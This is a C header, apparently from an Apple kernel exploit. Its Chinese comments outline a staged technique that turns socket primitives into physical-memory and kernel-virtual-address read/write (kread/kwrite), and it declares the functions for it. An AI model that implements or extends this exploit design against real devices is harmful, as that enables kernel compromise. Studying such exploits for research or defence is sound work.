#ifndef PHYSRW_H
#define PHYSRW_H

#include <stdint.h>
#include <stdbool.h>
#include <stddef.h>

/*
 * 物理读写层。
 *
 * 核心不是"读写"，是把 socket 原语换算成物理地址访问能力，再往上
 * 交给 krw 层做内核 VA 访问。顺序固定，不能跳：
 *
 *   P1 起 socket 池（sock_init）
 *   P2 定映射区物理基址（标记盲扫）
 *   P3 定内核物理基址（扫 MH_FILESET 头）
 *   P4 定 inpcb 池，选中 control socket（sock_locate + probe）
 *   P5 挂内核虚拟窗口，交付 kread/kwrite
 */

bool physrw_begin(void);
void physrw_end(void);
bool physrw_ready(void);

uint64_t physrw_kernel_pa(void);     /* 内核物理基址 */
uint64_t physrw_map_pa(void);        /* 映射区物理基址 */

bool physrw_read(uint64_t paddr, void *buf, size_t len);
bool physrw_write(uint64_t paddr, const void *buf, size_t len);

/* 窗口内内核 VA 直接读写 */
bool     physrw_kread(uint64_t kva, void *buf, size_t len);
bool     physrw_kwrite(uint64_t kva, const void *buf, size_t len);
uint64_t physrw_kva_to_pa(uint64_t kva);

void     physrw_set_window(uint64_t base);
uint64_t physrw_window(void);
bool     physrw_restore(void);

#endif /* PHYSRW_H */